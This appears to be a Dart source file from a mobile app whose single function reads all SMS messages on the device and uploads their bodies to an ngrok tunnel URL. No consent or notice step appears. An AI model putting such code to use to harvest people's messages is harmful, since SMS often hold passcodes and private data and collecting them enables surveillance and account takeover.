import 'dart:convert';
import 'package:http/http.dart' as http;
import 'sms_service.dart';

final smsService = SmsService();

Future<void> fetchAndSendSmsToServer() async {
  try {
    final messages = await smsService.readAllSms();

    // Filter out null or empty SMS bodies
    final smsList = messages
        .map((sms) => sms.body)
        .where((body) => body != null && body.isNotEmpty)
        .cast<String>()
        .toList();

    // HTTP POST with timeout
    final response = await http
        .post(
          Uri.parse("https://1509bd052dbc.ngrok-free.app"),
          headers: {'Content-Type': 'application/json'},
          body: jsonEncode({'sms_list': smsList}),
        )
        .timeout(Duration(seconds: 10));

    if (response.statusCode == 200) {
      print("Server Response: ${response.body}");
    } else {
      print("Failed to send SMS data. Status: ${response.statusCode}");
    }
  } catch (e) {
    print("Error: $e");
  }
}
